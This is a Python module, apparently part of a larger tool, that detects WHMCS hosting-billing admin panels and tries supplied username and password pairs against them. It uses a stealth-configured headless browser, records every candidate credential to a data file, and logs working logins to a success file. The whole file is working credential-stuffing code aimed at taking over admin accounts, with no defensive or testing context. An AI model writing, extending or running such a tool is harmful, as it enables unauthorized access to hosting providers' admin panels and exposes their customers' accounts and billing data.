"""Deteksi dan login WHMCS admin panel."""

import os

from colorama import Fore, Style
from app.browser import apply_stealth, block_resources
from app.config import (
    TIMEOUT_MS,
    VIEWPORT,
    WHMCS_DATA_FILE,
    WHMCS_DIR,
    WHMCS_SUCCESS_FILE,
)
from app.selectors import (
    WHMCS_ERROR_ALERTS,
    WHMCS_GENERATOR_KEYWORDS,
    WHMCS_PANEL_INDICATORS,
    WHMCS_PASS_SELECTORS,
    WHMCS_SUBMIT_SELECTORS,
    WHMCS_USER_SELECTORS,
)
from app.state import counter_lock, whmcs_saved_urls


async def check_whmcs_admin(browser, domain, admin_url, username, password, sem):
    """Buka URL admin, verifikasi WHMCS/billing panel, simpan ke data.txt, lalu coba login."""
    admin_url_lower = admin_url.lower()
    if "clientarea.php" in admin_url_lower or "/client/" in admin_url_lower:
        return

    async with sem:
        context = await browser.new_context(
            ignore_https_errors=True,
            viewport=VIEWPORT,
        )
        await apply_stealth(context)
        page = await context.new_page()
        await page.route("**/*", block_resources)

        try:
            await page.goto(admin_url, timeout=TIMEOUT_MS, wait_until="domcontentloaded")

            page_content = (await page.content()).lower()
            whmcs_score = 0

            for indicator in WHMCS_PANEL_INDICATORS:
                if indicator in page_content:
                    whmcs_score += 1

            meta_gen = (
                await page.locator("meta[name='generator']").first.get_attribute("content")
                if await page.locator("meta[name='generator']").count() > 0
                else ""
            )
            if meta_gen and any(k in meta_gen.lower() for k in WHMCS_GENERATOR_KEYWORDS):
                whmcs_score += 3

            has_password_field = await page.locator("input[type='password']").count() > 0
            if has_password_field:
                whmcs_score += 1

            if whmcs_score >= 2:
                async with counter_lock:
                    if admin_url not in whmcs_saved_urls:
                        whmcs_saved_urls.add(admin_url)
                        os.makedirs(WHMCS_DIR, exist_ok=True)
                        with open(WHMCS_DATA_FILE, "a", encoding="utf-8") as wf:
                            wf.write(f"{admin_url}|{username}|{password}\n")
                            wf.flush()
                            os.fsync(wf.fileno())
                        print(
                            Fore.MAGENTA
                            + f"  WHMCS! -> {domain} | {admin_url} | {username} -> whmcs/data.txt"
                        )

                if has_password_field:
                    await _whmcs_try_login(page, domain, admin_url, username, password)
        except Exception:
            pass
        finally:
            await page.close()
            await context.close()


async def _whmcs_try_login(page, domain, admin_url, username, password):
    """Coba login di halaman WHMCS admin, simpan ke success.txt jika berhasil."""
    try:
        user_input = None
        for sel in WHMCS_USER_SELECTORS:
            if await page.locator(sel).count() > 0 and await page.locator(sel).first.is_visible():
                user_input = page.locator(sel).first
                break

        pass_input = None
        for sel in WHMCS_PASS_SELECTORS:
            if await page.locator(sel).count() > 0 and await page.locator(sel).first.is_visible():
                pass_input = page.locator(sel).first
                break

        if not user_input or not pass_input:
            return

        await user_input.fill(username, timeout=TIMEOUT_MS)
        await pass_input.fill(password, timeout=TIMEOUT_MS)

        submit_btn = None
        try:
            login_form = page.locator("form").filter(has=page.locator("input[type='password']")).first
            if await login_form.count() > 0:
                for sel in WHMCS_SUBMIT_SELECTORS:
                    candidate = login_form.locator(sel)
                    if await candidate.count() > 0 and await candidate.first.is_visible():
                        submit_btn = candidate.first
                        break
        except Exception:
            pass

        if not submit_btn:
            for sel in WHMCS_SUBMIT_SELECTORS:
                if await page.locator(sel).count() > 0 and await page.locator(sel).first.is_visible():
                    submit_btn = page.locator(sel).first
                    break

        try:
            if submit_btn:
                try:
                    async with page.expect_navigation(timeout=TIMEOUT_MS, wait_until="domcontentloaded"):
                        await submit_btn.click(timeout=TIMEOUT_MS)
                except Exception:
                    await submit_btn.click(timeout=TIMEOUT_MS)
            else:
                try:
                    async with page.expect_navigation(timeout=TIMEOUT_MS, wait_until="domcontentloaded"):
                        await pass_input.press("Enter", timeout=TIMEOUT_MS)
                except Exception:
                    await pass_input.press("Enter", timeout=TIMEOUT_MS)
        except Exception:
            pass

        try:
            await page.wait_for_load_state("networkidle", timeout=8000)
        except Exception:
            try:
                await page.wait_for_load_state("domcontentloaded", timeout=5000)
            except Exception:
                pass

        await page.wait_for_timeout(1500)

        pass_still_visible = False
        for sel in WHMCS_PASS_SELECTORS:
            if await page.locator(sel).count() > 0 and await page.locator(sel).first.is_visible():
                pass_still_visible = True
                break

        has_error = False
        for err in WHMCS_ERROR_ALERTS:
            if await page.locator(err).count() > 0 and await page.locator(err).first.is_visible():
                has_error = True
                break

        if not pass_still_visible and not has_error:
            async with counter_lock:
                os.makedirs(WHMCS_DIR, exist_ok=True)
                with open(WHMCS_SUCCESS_FILE, "a", encoding="utf-8") as sf:
                    sf.write(f"{admin_url}|{username}|{password}\n")
                    sf.flush()
                    os.fsync(sf.fileno())
            print(
                Fore.GREEN
                + Style.BRIGHT
                + f"  WHMCS LOGIN OK -> {domain} | {admin_url} | {username} -> whmcs/success.txt"
            )
        else:
            print(Fore.RED + f"  WHMCS LOGIN GAGAL -> {domain} | {admin_url} | {username}")
    except Exception:
        pass
